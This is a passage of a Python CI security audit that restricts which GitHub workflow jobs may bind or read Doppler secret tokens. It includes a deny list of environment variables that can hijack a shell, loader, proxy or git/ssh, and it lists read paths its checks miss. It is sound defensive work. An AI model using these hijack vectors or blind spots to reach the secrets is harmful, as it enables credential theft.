# RESIDUALS (each fails CLOSED: the job gets the stand-in and dies, it never leaks): a script RUN (not sourced)
# by an invoked script, i.e. beyond the followed depth; a non-.sh reader (py/ts/js) of the token; a terraform
# call inside a heredoc body; one inside a quoted `bash -c '...'` string (the last two are read as data); and an
# indirect read (`printenv NAME`, `${!var}`), which DTF_READ_RE does not see. The composite nesting bound is NOT
# a residual: a composite one level past DTF_COMPOSITE_DEPTH (3) reds as unclassified, it is never skipped.
# DTF_MUST_NEED pins the jobs that touch user volumes or rotate keys: a same-diff removal of a job's opt-in, its
# G8c entry and its derivation together cannot withhold the token from them (CPO, decision-challenges.md).
DTF_MUST_NEED = ({"workflows/apply-web-platform-infra.yml::%s" % n for n in (
                     "workspaces_luks_cutover", "registry_luks_recut",
                     "inngest_host_replace", "registry_host_replace", "git_data_host_replace")} |
                 {"workflows/workspaces-luks-recut.yml::workspaces_luks_recut",
                  "workflows/inngest-key-rotate.yml::apply1", "workflows/inngest-key-rotate.yml::apply2",
                  "workflows/key-rotate.yml::apply"}
                 if CHECK_GIT else {"workflows/tierb-apply.yml::apply"})
g8d_bad = []
if dtf_derived != DTF_OPTIN_EXPECTED:
    g8d_bad.append("derived-vs-G8c-map: %s" % optin_diff(dtf_derived, DTF_OPTIN_EXPECTED))
# The CAUSE of each derived need that disagrees with the map or the opt-ins (its first reason), so a mismatch
# names the job and why it needs the token, not merely that the sets differ.
_g8d_odd = (set(dtf_derived) ^ set(DTF_OPTIN_EXPECTED)) | (set(dtf_derived) ^ set(dtf_optin))
if any(k in dtf_why for k in _g8d_odd):
    g8d_bad.append("why=%s" % {k: dtf_why[k][:120] for k in sorted(_g8d_odd) if k in dtf_why})
if dtf_derived != dtf_optin:
    g8d_bad.append("opted-in-vs-derived: %s" % optin_diff(dtf_optin, dtf_derived))
if not DTF_MUST_NEED <= set(dtf_derived):
    g8d_bad.append("pinned-not-derived=%s" % sorted(DTF_MUST_NEED - set(dtf_derived)))
if dtf_uncl:
    g8d_bad.append("unclassified=%s" % dtf_uncl[:4])
# Root floor 5 (measured 2026-12-09): apps/keyward/infra, apps/web-platform/infra and its git-data-root-key,
# inngest-provision-rehearsal and rung2-rehearsal roots.
if len(dtf_roots) < (5 if CHECK_GIT else 1):
    g8d_bad.append("doppler-provider roots=%d" % len(dtf_roots))
if len(dtf_pop) < max(1, len(DTF_OPTIN_EXPECTED)):
    g8d_bad.append("broad loader jobs scanned=%d" % len(dtf_pop))
check("G8d: the doppler-token-tf opt-ins equal the needs set derived from the tree (terraform plan/apply/destroy/"
      "import/refresh on a doppler-provider root, or a read of the token, in a run body, a local composite action or an invoked/sourced "
      "script), with no unclassified job [%d broad loader jobs, %d roots, %d derived needs]"
      % (len(dtf_pop), len(dtf_roots), len(dtf_derived)),
      not g8d_bad, " ".join(g8d_bad))

# G8k (#12158, plan Guard 3) -- the EXACT inngest-flip-read-token map. The loader WITHHOLDS every key whose name
# carries the stem INNGEST_FLIP_READ and delivers DOPPLER_TOKEN_INNGEST_FLIP_READ (a reader of every
# soleur-inngest/prd key: the Redis LUKS passphrase, the TLS key, the Inngest signing and event keys) only to a
# job that opts in. Same walker as G6q/G8a/G8c (loader_optins: present and anything but the literal `false`
# counts, compared by exact string under the bool-free _G8StrLoader, so `true`, "true" and 'true' are all the
# string true), and the same reviewed-map shape as G8c. The live tree has ONE member, inngest_host_replace, whose
# inherited-done check and pre-destroy interlocks read the token (#12158 PR 2). A second job needs a line here AND the
# `with:` line on its loader step, in the same PR (runbook infra-credential-tiers-8209.md). Values must be the literal
# true: an `${{ ... }}` expression (or yes/1) reds, here and in the map itself. The CHECK_GIT split is the one
# DTF_OPTIN_EXPECTED has: no fixture job opts in.
IFR_OPTIN_EXPECTED = {"workflows/apply-web-platform-infra.yml::inngest_host_replace": "true"} if CHECK_GIT else {}
ifr_optin = loader_optins("inngest-flip-read-token")
g8k_bad = ["map value %s=%r is not the literal true" % (k, v) for k, v in sorted(IFR_OPTIN_EXPECTED.items()) if v != "true"]
g8k_bad += ["opt-in value %s=%r is not the literal true" % (k, v) for k, v in sorted(ifr_optin.items()) if v != "true"]
check("G8k: exactly the jobs in IFR_OPTIN_EXPECTED (one live job, #12158) opt in to inngest-flip-read-token, each "
      "with the literal value true [%d opted in, %d expected]" % (len(ifr_optin), len(IFR_OPTIN_EXPECTED)),
      ifr_optin == IFR_OPTIN_EXPECTED and not g8k_bad,
      "%s %s" % (optin_diff(ifr_optin, IFR_OPTIN_EXPECTED), g8k_bad[:5]))

# G8e (#13623-B) -- exactly the three R2 jobs name the R2 read token, and only as the value of the loader
# step's `doppler-token-r2-account-tokens` input; the drift job's value is exactly its web-leg expression (an
# exact-string match: no whitespace normalisation). Every parsed YAML value under workflows/ and actions/ is
# walked (job/step/workflow env:, with:, run:, if:), with SEC_REF's spelling tolerance plus the bracket form;
# the loader's own action.yml is the consumer and is excluded from the walk. Dynamic/non-static
# access (`secrets.*`, `secrets[...]`, `toJSON(secrets)`, bare `secrets` in `${{ ... }}` or `if:`)
# is the G1e limb. ENV_SECRETS membership makes
# G1b/G1c force a Tier-B environment on any job naming it, independently of this row. Outside workflows/,
# only the allow-listed files may name the secret at all.
R2T_NAME = "DOPPLER_TOKEN_R2_ACCOUNT_TOKENS"
R2T_INPUT = "doppler-token-r2-account-tokens"
R2T_REF = re.compile(r"secrets\s*(?:\.\s*%s(?![A-Za-z0-9_])|\[\s*['\"]%s['\"]\s*\])" % (R2T_NAME, R2T_NAME), re.I)
R2T_PLAIN = "${{ secrets.%s }}" % R2T_NAME
R2T_DRIFT = "${{ matrix.directory == 'apps/web-platform/infra' && secrets.%s || '' }}" % R2T_NAME
R2T_EXPECTED = {jid: (R2T_DRIFT if v == R2_DRIFT_EXPR else R2T_PLAIN) for jid, v in R2_OPTIN_EXPECTED.items()}
R2T_ALLOW = {"tests/scripts/test-infra-privileged-tier-census.sh", ".github/actions/infra-credentials/action.yml",
             ".github/actions/infra-credentials/infra-credentials.test.sh",
             "apps/web-platform/infra/variables.tf",          # the cf_api_token_r2* scope ledger (comments only)
             "scripts/encryption-posture-ledger.json"}        # the posture ledger's delivery row
def r2t_walk(node, path, sink, pat=R2T_REF):
    if isinstance(node, dict):
        for k, v in node.items():
            if isinstance(k, str) and pat.search(k):
                sink.append((path + ["<key:%s>" % k], k))
            r2t_walk(v, path + [str(k)], sink, pat)
    elif isinstance(node, list):
        for i, v in enumerate(node):
            r2t_walk(v, path + [i], sink, pat)
    elif node is not None and pat.search(str(node)):
        sink.append((path, str(node)))
g8e_refs, g8e_bad = {}, []
for rel, (doc, text) in sorted(docs.items()):
    if rel.startswith(G8_LOADER_TARGET + "/"):
        continue
    sink = []
    raw = raw_doc(rel, text)
    r2t_walk(raw, [], sink)
    for path, val in sink:
        ok_site = (rel.startswith("workflows/") and len(path) == 6 and path[0] == "jobs" and path[2] == "steps"
                   and path[4] == "with" and path[5] == R2T_INPUT)
        if ok_site:
            st = ((raw.get("jobs") or {}).get(path[1]) or {}).get("steps")[path[3]]
            ok_site = isinstance(st, dict) and is_loader(st.get("uses"))
        if not ok_site:
            g8e_bad.append("%s names the R2 read token at %s (only a loader step's %s input may)"
                           % (rel, ".".join(str(x) for x in path), R2T_INPUT))
            continue
        jid = "%s::%s" % (rel, path[1])
        g8e_refs.setdefault(jid, []).append(val)
for jid, vals in sorted(g8e_refs.items()):
    if jid not in R2T_EXPECTED:
        g8e_bad.append("%s is not an R2 job" % jid)
    elif vals != [R2T_EXPECTED[jid]]:
        g8e_bad.append("%s passes %r (want exactly %r)" % (jid, vals, R2T_EXPECTED[jid]))
    if jid not in r2_optin:
        g8e_bad.append("%s names the R2 read token without opting in to r2-account-tokens" % jid)
if set(g8e_refs) != set(R2T_EXPECTED):
    g8e_bad.append("jobs naming it=%d want the G8a set %s" % (len(g8e_refs), sorted(set(R2T_EXPECTED) - set(g8e_refs))))
if CHECK_GIT:
    r = subprocess.run(["git", "-C", REPO, "grep", "-l", "-I", "-i", R2T_NAME], capture_output=True, text=True)
    g8e_outside = [l for l in r.stdout.split("\n") if l]
else:
    g8e_outside = []
    for dp, dn, fn in os.walk(REPO):
        dn[:] = [d for d in dn if d not in SH_SKIP_DIRS]
        for f in fn:
            p = os.path.join(dp, f)
            if R2T_NAME.lower() in open(p, encoding="utf-8", errors="replace").read().lower():
                g8e_outside.append(os.path.relpath(p, REPO))
for rel in sorted(g8e_outside):
    if (rel.startswith(".github/workflows/") or rel in R2T_ALLOW or rel.startswith("knowledge-base/")
            or rel.endswith(".md")):
        continue
    g8e_bad.append("%s names the R2 read token outside workflows/ and the allow-list" % rel)
check("G8e: exactly the R2 jobs name secrets.%s, each only as its loader step's %s input with its exact value "
      "(the drift job's web-leg expression), and no file outside workflows/ and the allow-list names it "
      "[%d jobs naming it, %d expected]" % (R2T_NAME, R2T_INPUT, len(g8e_refs), len(R2T_EXPECTED)),
      not g8e_bad, g8e_bad[:5])

# G8g (#13626, user-impact F3) -- every repo script, and every workflow or local composite `run:` body, that READS
# the token also NAMES the loader's withheld stand-in. The stand-in matches `^dp\.pt\.` on purpose, so a
# shape-only check accepts it and the job would die on an opaque 401; the named refusal turns a future G8d
# misclassification into a diagnosable verdict. This row checks PRESENCE of the literal in the reader (or in a
# file it sources), not that a refusal precedes each read: a reader whose literal sits only in a setup check
# (key-rotate.sh) satisfies it. The literal is the loader's own (DTF_STANDIN above). A READ is DTF_READ_RE, the
# predicate G8d's shell scan uses (`$NAME`, `${NAME`, `${{ env.NAME }}`); a name in prose, an allow-list
# (`case "$v" in ...|TF_VAR_doppler_token_tf)`), a --preserve-env list or a `${!NAME*}` listing is not.
# RESIDUAL: an indirect read (`printenv NAME`, `${!var}`) is not seen.
# Population: every `.sh` (comments and heredoc bodies excluded; knowledge-base/ excluded; test suites excluded
# BY FILENAME only, `*.test.sh` / `test-*.sh`, since tests/scripts/lib/ holds gate scripts workflows run), plus
# every workflow job step and local composite step `run:` body (the loader, the token's producer, excluded).
# Reader floor 6 (measured 2026-12-09): scripts/{inngest-key-rotate,key-rotate,mint-origin-ca-cert,
# web-host-escrow-preflight}.sh, apps/web-platform/infra/scripts/web-probes-token-rotation-verify.sh, and the
# inngest-provision-rehearsal.yml teardown step "Assert no scratch Doppler environment remains".
G8G_SKIP = SH_SKIP_DIRS | {"knowledge-base"}
def g8g_is_test(rel):
    f = posixpath.basename(rel)
    return f.endswith(".test.sh") or f.startswith("test-")
def g8g_sources(text, rel):
    for line in sh_code_lines(text):
        line = dtf_dequote(line)
        for m in DTF_SRC.finditer(line):
            if not in_code(line, m.start(1)):
                continue
            ref = m.group(1).strip("\"'")
            tail = re.sub(r"^(?:\$\((?:[^()]|\([^()]*\))*\)|\$\{?[A-Za-z_][A-Za-z0-9_]*\}?)/", "", ref)
            for c in (posixpath.normpath(posixpath.join(posixpath.dirname(rel), tail)), posixpath.normpath(tail)):
                if os.path.isfile(os.path.join(REPO, c)):
                    yield c
                    break
g8g_units = []  # (label, repo-relative path for source resolution, text)
for dp, dn, fn in os.walk(REPO):
    dn[:] = [d for d in dn if d not in G8G_SKIP]
    for f in fn:
        rel = os.path.relpath(os.path.join(dp, f), REPO).replace(os.sep, "/")
        if f.endswith(".sh") and not g8g_is_test(rel):
            g8g_units.append((rel, rel, open(os.path.join(REPO, rel), encoding="utf-8", errors="replace").read()))
for rel, (doc, text) in sorted(docs.items()):
    if rel.startswith(G8_LOADER_TARGET + "/"):
        continue
    runs_ = doc.get("runs")
    jobs_ = doc.get("jobs")
    for jn, body in sorted(jobs_.items() if isinstance(jobs_, dict) else []):
        for i, st in enumerate((body.get("steps") or []) if isinstance(body, dict) else []):
            if isinstance(st, dict) and st.get("run"):
                g8g_units.append(("%s::%s step %d" % (rel, jn, i), ".github/" + rel, str(st["run"])))
    for i, st in enumerate((runs_.get("steps") or []) if isinstance(runs_, dict) else []):
        if isinstance(st, dict) and st.get("run"):
            g8g_units.append(("%s step %d" % (rel, i), ".github/" + rel, str(st["run"])))
g8g_pop, g8g_bad = [], []
if DTF_STANDIN is None:
    g8g_bad.append("%s has %d `readonly DTF_STANDIN='...'` lines, want exactly 1 (the literal this row checks for)"
                   % (LOADER_REL, len(DTF_STANDIN_LINES)))
for label, srel, text in g8g_units:
    code = "\n".join(sh_code_lines(text))
    if not DTF_READ_RE.search(code):
        continue
    g8g_pop.append(label)
    if DTF_STANDIN is not None and (DTF_STANDIN in code or any(
            DTF_STANDIN in "\n".join(sh_code_lines(open(os.path.join(REPO, s), encoding="utf-8", errors="replace").read()))
            for s in g8g_sources(text, srel))):
        continue
    g8g_bad.append(label)
check("G8g: every repo script and workflow/composite run body that reads DOPPLER_TOKEN_TF names the loader's withheld "
      "stand-in (the literal read from the loader's readonly DTF_STANDIN line), itself or in a file it sources -- "
      "presence of the refusal literal, not proof that it guards each read [%d readers]" % len(g8g_pop),
      len(g8g_pop) >= (6 if CHECK_GIT else 1) and not g8g_bad,
      "readers=%d missing-refusal=%s" % (len(g8g_pop), sorted(g8g_bad)[:6]))

# G8h (#13626 structural S1/S2; #13832) -- WHERE named `secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED` references
# may be bound. That token reads soleur-infra-privileged/prd, which holds the REAL DOPPLER_TOKEN_TF (broad R2
# copies were deleted by R2-O4/#13623 on 2026-12-10), so a job binding it outside the loader (a step env:, a
# non-loader Tier-B job) reaches what G8c/G8d withhold, with no row firing.
# Every parsed YAML value under workflows/ and actions/ is walked as G8e walks (any key, any depth; SEC_REF's
# spelling tolerance plus the bracket form). A `description:` is excluded ONLY at the schema positions GitHub
# never evaluates (g8h_is_schema_text): `on.workflow_call.{inputs,secrets,outputs}.<n>.description` and
# `on.workflow_dispatch.inputs.<n>.description` in a workflow; the top-level `description` and
# `{inputs,outputs}.<n>.description` in an action. A step `env:`/`with:` key that happens to be named
# `description` IS evaluated and handed to the step, so it is judged like any other site (four-seat P2, mutants
# m6/m6w/m8). The ONLY sites allowed are the shapes present on 2026-12-09 (the receipt prints each shape's
# live count; only loader >= 1 is gated, the counts are not pinned):
#   loader   a loader step's `with: doppler-token-infra-privileged`, any value (the loader consumes it in-process);
#   mint     `with: doppler-token` on a mint-infra-app-token step with `doppler-project: soleur-infra-privileged`
#            (G7f's broad shape: apply-github-infra.yml::apply);
#   pass     `jobs.<j>.secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED` on a job calling a LOCAL reusable workflow, the
#            value exactly the same-named secret (apply-web-platform-infra.yml -> bastion-host-create/-replace).
#            At runtime it carries '': the secret is environment-only and a calling job cannot declare
#            `environment:` (it matters only if a repo/org secret of that name is ever created). The callee is a
#            workflow under workflows/, so its own binding sites are re-walked by this same row;
#   present  an `env:` value that is exactly the presence boolean `${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED != '' }}`
#            (git-data-cutover.yml::cutover): a bit, never the value.
# Any other named reference site reds, naming file::job and the path (dynamic/non-static `secrets` access is
# the G1e limb). A new shape is a reviewed edit here.
INFRA_PRIV = "DOPPLER_TOKEN_INFRA_PRIVILEGED"
G8H_REF = re.compile(r"secrets\s*(?:\.\s*%s(?![A-Za-z0-9_])|\[\s*['\"]%s['\"]\s*\])" % (INFRA_PRIV, INFRA_PRIV), re.I)
G8H_PLAIN = re.compile(r"^\$\{\{\s*secrets\s*\.\s*%s\s*\}\}$" % INFRA_PRIV, re.I)
G8H_PRESENT = re.compile(r"^\$\{\{\s*secrets\s*\.\s*%s\s*!=\s*''\s*\}\}$" % INFRA_PRIV, re.I)
def g8h_is_schema_text(rel, path):
    """True only for a `description:` at a schema position GitHub never evaluates (never a step env:/with: key)."""
    if not path or path[-1] != "description":
        return False
    if rel.startswith("actions/"):
        return len(path) == 1 or (len(path) == 3 and path[0] in ("inputs", "outputs"))
    return (len(path) == 5 and path[0] == "on"
            and ((path[1] == "workflow_call" and path[2] in ("inputs", "secrets", "outputs"))
                 or (path[1] == "workflow_dispatch" and path[2] == "inputs")))
def g8h_shape(raw, path, val):
    """The allowed shape name for one binding site, or None."""
    if path and str(path[-1]).startswith("<key:"):
        return None
    jb = ((raw.get("jobs") or {}).get(path[1]) if len(path) > 1 and path[0] == "jobs" and isinstance(raw.get("jobs"), dict)
          else None)
    if not isinstance(jb, dict):
        jb = None
    if jb is not None and len(path) == 6 and path[2] == "steps" and path[4] == "with":
        st = (jb.get("steps") or [])[path[3]]
        if isinstance(st, dict) and is_loader(st.get("uses")) and path[5] == "doppler-token-infra-privileged":
            return "loader"
        if (isinstance(st, dict) and g7f_is_comp(st.get("uses")) and path[5] == "doppler-token"
                and str((st.get("with") or {}).get("doppler-project", "")) == G7F_BROAD):
            return "mint"
    if (jb is not None and len(path) == 4 and path[2] == "secrets" and str(path[3]).upper() == INFRA_PRIV
            and str(jb.get("uses") or "").startswith("./.github/workflows/") and G8H_PLAIN.match(val)):
        return "pass"
    if len(path) >= 2 and path[-2] == "env" and G8H_PRESENT.match(val):
        return "present"
    return None
g8h_sites, g8h_bad = {}, []
for rel, (doc, text) in sorted(docs.items()):
    sink = []
    raw = raw_doc(rel, text)
    r2t_walk(raw, [], sink, G8H_REF)
    for path, val in sink:
        if g8h_is_schema_text(rel, path):
            continue
        shape = g8h_shape(raw, path, val.strip())
        who = "%s::%s" % (rel, path[1]) if len(path) > 1 and path[0] == "jobs" else rel
        if shape is None:
            g8h_bad.append("%s binds secrets.%s at %s (%r): not the loader input, the mint broad shape, a named "
                           "workflow_call pass-through or the presence boolean"
                           % (who, INFRA_PRIV, ".".join(str(x) for x in path), val.strip()[:80]))
        else:
            g8h_sites[shape] = g8h_sites.get(shape, 0) + 1
check("G8h: named secrets.%s references are bound only as a loader step's doppler-token-infra-privileged input, the mint-infra-app-token "
      "broad shape, a named workflow_call pass-through or the presence boolean (dynamic access: G1e) [%s]"
      % (INFRA_PRIV, ", ".join("%s=%d" % kv for kv in sorted(g8h_sites.items())) or "no sites"),
      g8h_sites.get("loader", 0) >= 1 and not g8h_bad, g8h_bad[:4])

# (#10582 G1b PR-B) G8h-ssh — WHERE named `secrets.DOPPLER_TOKEN_SSH_BRIDGE` references may be
# bound. That token reads `soleur-ssh-bridge/prd`, which holds the root-SSH bridge trio, so every
# reference site must sit in a job with a LITERAL Tier-B `environment:` and take one of exactly
# three reviewed shapes:
#   bridge           a `./.github/actions/cf-tunnel-ssh-bridge` step's `with.doppler-token-ssh-bridge`;
#   ssh_token_gate   `workflows/apply-web-platform-infra.yml::apply` run-step `id: ssh_token_gate` `env.DOPPLER_TOKEN`;
#   ssh_token_drift  `workflows/scheduled-terraform-drift.yml::drift-check` run-step `id: ssh_token_drift` `env.DOPPLER_TOKEN`.
_jobs_by_key = {(j.rel, j.name): j for j in jobs}
def g8h_ssh_shape(rel, raw, path, val):
    if path and str(path[-1]).startswith("<key:"):
        return None
    if len(path) < 2 or path[0] != "jobs":
        return None
    jobj = _jobs_by_key.get((rel, path[1]))
    if jobj is None or not _is_literal_tier_b(jobj):
        return None
    jb = (raw.get("jobs") or {}).get(path[1]) if isinstance(raw.get("jobs"), dict) else None
    if not isinstance(jb, dict):
        return None
    if len(path) == 6 and path[2] == "steps" and path[4] == "with" and path[5] == "doppler-token-ssh-bridge":
        st = (jb.get("steps") or [])[path[3]]
        if (isinstance(st, dict) and isinstance(st.get("uses"), str)
                and st["uses"].strip().rstrip("/") == G1J_SSH_CANON
                and G8H_SSH_PLAIN.match(val)):
            return "bridge"
    if len(path) == 6 and path[2] == "steps" and path[4] == "env" and path[5] == "DOPPLER_TOKEN" and G8H_SSH_PLAIN.match(val):
        st = (jb.get("steps") or [])[path[3]]
        if isinstance(st, dict) and "uses" not in st and isinstance(st.get("run"), str):
            sid = st.get("id")
            if rel == os.path.join("workflows", "apply-web-platform-infra.yml") and path[1] == "apply" and sid == "ssh_token_gate":
                return "ssh_token_gate"
            if rel == os.path.join("workflows", "scheduled-terraform-drift.yml") and path[1] == "drift-check" and sid == "ssh_token_drift":
                return "ssh_token_drift"
    return None
g8h_ssh_sites, g8h_ssh_bad = {}, []
if parse_err:
    g8h_ssh_bad.append("cause=parse_err (%r)" % (parse_err[:4],))
for rel, (doc, text) in sorted(docs.items()):
    sink = []
    raw = raw_doc(rel, text)
    r2t_walk(raw, [], sink, G8H_SSH_REF)
    for path, val in sink:
        if g8h_is_schema_text(rel, path):
            continue
        shape = g8h_ssh_shape(rel, raw, path, val.strip())
        who = "%s::%s" % (rel, path[1]) if len(path) > 1 and path[0] == "jobs" else rel
        if shape is None:
            g8h_ssh_bad.append("%s cause=unapproved_ssh_bridge_binding at %s (%r)"
                               % (who, ".".join(str(x) for x in path), val.strip()[:80]))
        else:
            g8h_ssh_sites[shape] = g8h_ssh_sites.get(shape, 0) + 1
if CHECK_GIT:
    if g8h_ssh_sites.get("ssh_token_gate", 0) != 1:
        g8h_ssh_bad.append("cause=ssh_token_gate_count (%d != 1)" % g8h_ssh_sites.get("ssh_token_gate", 0))
    if g8h_ssh_sites.get("ssh_token_drift", 0) != 1:
        g8h_ssh_bad.append("cause=ssh_token_drift_count (%d != 1)" % g8h_ssh_sites.get("ssh_token_drift", 0))
check("G8h-ssh: named secrets.%s references sit only in literal-Tier-B jobs and only as cf-tunnel-ssh-bridge "
      "with.doppler-token-ssh-bridge, apply::ssh_token_gate, or drift-check::ssh_token_drift [%s]"
      % (SSH_BRIDGE_SECRET, ", ".join("%s=%d" % kv for kv in sorted(g8h_ssh_sites.items())) or "no sites"),
      g8h_ssh_sites.get("bridge", 0) >= 1 and not g8h_ssh_bad, g8h_ssh_bad[:4])

# MAINTAINING G8i (#13696 / ADR-241 S5; ref #10431):
#   Every step preceding any `./.github/actions/infra-credentials` call (or broad
#   `./.github/actions/mint-infra-app-token` call with doppler-project: soleur-infra-privileged)
#   in every loader / broad-mint job MUST be either:
#     (Layer 1) an exact 40-hex SHA-pinned `uses:` in G8I_ALLOWED_USES or G8I_JOB_SCOPED_USES, or
#     (Layer 2) a unique reviewed `(wf, jid, step_name)` in G8I_ALLOWED_PRE_RUNS with `shell` in {None, "bash"}
#               satisfying the static body invariants below (no GITHUB_ENV writes, no sudo, no
#               /etc/ld.so.preload, no pipe-to-shell or process-subst download, GITHUB_PATH only on
#               the two pinned Doppler CLI installs writing only "$d", npm ci --ignore-scripts only on
#               heartbeat-live-reconcile).
#     (Layer 3) No workflow, job, or pre-loader/protected step `env:` (idx <= last_protected_idx)
#               may set any shell-launch, linker, TLS/DNS/proxy, interpreter, git/ssh, or unexpected
#               DOPPLER_*/DOPPLER-* steering key; workflow/job `defaults.run.shell` must be absent
#               or "bash" (fail-closed on non-dict defaults/defaults.run); no `job.container:`; no
#               case-variant structural YAML keys (`ENV:`, `USES:`, `RUN:`, etc.).
#   Cross-suite boundary pairing: `git-data-cutover.yml::wipe` allow-lists `./.github/actions/cf-tunnel-ssh-bridge`
#   before the loader; its own `$GITHUB_ENV` export contract is closed by `bridge-run-bodies.test.sh` (B3/T5/G1)
#   and `git-data-wipe-access.test.sh`, and G8i statically audits `actions/cf-tunnel-ssh-bridge/action.y*ml` below.
G8I_ALLOWED_USES = {
    "actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5",
    "hashicorp/setup-terraform@5e8dbf3c6d9deaf4193ca7a8fb23f2ac83bb6c85",
}
G8I_JOB_SCOPED_USES = {
    ("git-data-cutover.yml", "wipe"): {"./.github/actions/cf-tunnel-ssh-bridge"},
    ("scheduled-terraform-drift.yml", "heartbeat-live-reconcile"): {
        "oven-sh/setup-bun@3d267786b128fe76c2f16a390aa2448b815359f3",
        "actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020",
    },
}
G8I_ALLOWED_PRE_RUNS = {
    ("apply-git-data-root-key.yml", "apply", "Validate dispatch inputs"),
    ("apply-github-infra.yml", "apply", "Assert the tree being applied is main's current tree"),
    ("apply-github-infra.yml", "apply", "Verify required secrets present"),
    ("apply-web-platform-infra.yml", "inngest_host_replace", "Validate typed confirm (inngest-host-replace)"),
    ("apply-web-platform-infra.yml", "registry_host_replace", "Boot-image asset gate (preflight P6, --check-asset)"),
    ("apply-web-platform-infra.yml", "registry_region_migrate", "Boot-image asset gate (preflight P6, --check-asset)"),
    ("apply-web-platform-infra.yml", "registry_luks_recut", "Boot-image asset gate (preflight P6, --check-asset)"),
    ("apply-web-platform-infra.yml", "git_data_host_replace", "Validate dispatch inputs (rotate confirm token)"),
    ("bastion-host-replace.yml", "bastion_host_replace", "Require main"),
    ("cf-lb-overlay.yml", "ga_pool_update", "Pre-dispatch audit gate (serve only — fail-closed BEFORE credentials and plan)"),
    ("git-data-cutover.yml", "cutover", "Validate mode + confirm token"),
    ("git-data-cutover.yml", "cutover", "Install Doppler CLI (pinned)"),
    ("git-data-cutover.yml", "cutover", "Flag precheck (mode-aware read of GIT_DATA_STORE_ENABLED)"),
    ("git-data-cutover.yml", "cutover", "Nothing to rollback"),
    ("git-data-cutover.yml", "cutover", "Verify required secrets present"),
    ("git-data-cutover.yml", "wipe", "Validate mode, confirm token and ids (W1)"),
    ("git-data-cutover.yml", "wipe", "Install Doppler CLI (pinned; same release and sha256 as the credential loader)"),
    ("git-data-cutover.yml", "wipe", "Flag, soak and rollback-recency precheck (W3)"),
    ("git-data-cutover.yml", "wipe", "Origin run check (the detaching wipe run)"),
    ("git-data-cutover.yml", "wipe", "Hetzner identity read (W4)"),
    ("git-data-cutover.yml", "wipe", "Boot-signal read (W5)"),
    ("git-data-cutover.yml", "wipe", "Fetch git-data root key"),
    ("git-data-cutover.yml", "wipe", "Clear a leftover transient snapshot (snapshot_clear)"),
    ("git-data-cutover.yml", "wipe", "Host-side wipe assertion (W7)"),
    ("git-data-cutover.yml", "wipe", "Flag re-read (W7b)"),
    ("scheduled-terraform-drift.yml", "heartbeat-live-reconcile", "Install dependencies"),
    ("workspaces-luks-recut.yml", "workspaces_luks_recut", "RETIRED — refuse every workspaces-luks-recut dispatch (#6604 PR B)"),
}
G8I_GITHUB_PATH_STEPS = {
    ("git-data-cutover.yml", "cutover", "Install Doppler CLI (pinned)"),
    ("git-data-cutover.yml", "wipe", "Install Doppler CLI (pinned; same release and sha256 as the credential loader)"),
}
G8I_ALLOWED_PRE_DOPPLER_ENV = {
    ("apply-github-infra.yml", "apply", "Verify required secrets present"): {"DOPPLER_TOKEN_CHECK"},
    ("git-data-cutover.yml", "cutover", "Install Doppler CLI (pinned)"): {"DOPPLER_CLI_VERSION", "DOPPLER_CLI_SHA256"},
    ("git-data-cutover.yml", "cutover", "Flag precheck (mode-aware read of GIT_DATA_STORE_ENABLED)"): {"DOPPLER_TOKEN"},
    ("git-data-cutover.yml", "cutover", "Verify required secrets present"): {"DOPPLER_TOKEN_PRESENT"},
    ("git-data-cutover.yml", "wipe", "Install Doppler CLI (pinned; same release and sha256 as the credential loader)"): {"DOPPLER_CLI_VERSION", "DOPPLER_CLI_SHA256"},
    ("git-data-cutover.yml", "wipe", "Flag, soak and rollback-recency precheck (W3)"): {"DOPPLER_TOKEN"},
    ("git-data-cutover.yml", "wipe", "Hetzner identity read (W4)"): {"DOPPLER_TOKEN"},
    ("git-data-cutover.yml", "wipe", "Boot-signal read (W5)"): {"DOPPLER_TOKEN"},
    ("git-data-cutover.yml", "wipe", "Fetch git-data root key"): {"DOPPLER_TOKEN"},
    ("git-data-cutover.yml", "wipe", "Flag re-read (W7b)"): {"DOPPLER_TOKEN"},
}
G8I_FORBIDDEN_ENV_EXACT = {
    "BASH_ENV", "ENV", "SHELLOPTS", "BASHOPTS", "BASH_XTRACEFD", "PS4", "PROMPT_COMMAND", "IFS",
    "POSIXLY_CORRECT", "GLOBIGNORE", "CDPATH", "TMOUT", "BASH_COMPAT", "SHELL", "INPUTRC",
    "OPENSSL_CONF", "OPENSSL_MODULES", "OPENSSL_ENGINES", "GCONV_PATH",
    "HTTPS_PROXY", "HTTP_PROXY", "ALL_PROXY", "NO_PROXY",
    "SSL_CERT_FILE", "SSL_CERT_DIR", "GODEBUG", "SSLKEYLOGFILE",
    "CURL_CA_BUNDLE", "CURL_HOME", "CURL_SSL_BACKEND", "NETRC", "XDG_CONFIG_HOME",
    "HOSTALIASES", "LOCALDOMAIN", "RES_OPTIONS", "TAR_OPTIONS",
    "PATH", "HOME", "TMPDIR", "NODE_OPTIONS", "RUBYOPT",
    "GITHUB_ENV", "GITHUB_PATH", "RUNNER_TEMP", "GITHUB_WORKSPACE",
    "GIT_SSH", "GIT_SSH_COMMAND", "GIT_EXEC_PATH", "GIT_CONFIG", "GIT_CONFIG_GLOBAL",
    "GIT_CONFIG_SYSTEM", "GIT_CONFIG_PARAMETERS", "GIT_CONFIG_COUNT", "GIT_TEMPLATE_DIR",
    "GIT_DIR", "GIT_WORK_TREE", "GIT_ASKPASS", "SSH_ASKPASS", "SSH_AUTH_SOCK", "SSH_AGENT_PID",
}
G8I_FORBIDDEN_ENV_PREFIXES = ("BASH_FUNC_", "LD_", "PYTHON", "PERL5")
# Extract loader's pinned Doppler CLI version/sha256 for G8i parity on GITHUB_PATH install steps.
_g8i_loader_pin = None
if LOADER_REL in docs:
    _ld_raw = raw_doc(LOADER_REL, docs[LOADER_REL][1])
    for _lst in ((_ld_raw.get("runs") or {}).get("steps") or []):
        if isinstance(_lst, dict) and isinstance(_lst.get("env"), dict) and "DOPPLER_CLI_VERSION" in _lst["env"]:
            _g8i_loader_pin = (str(_lst["env"].get("DOPPLER_CLI_VERSION")), str(_lst["env"].get("DOPPLER_CLI_SHA256")))
            break

G8I_STRUCTURAL_KEYS = {"jobs", "steps", "uses", "run", "shell", "env", "defaults", "container", "services", "runs", "with"}
def _g8_check_structural_case(obj, where, bad_list):
    if not isinstance(obj, dict):
        return
    for raw_k in obj:
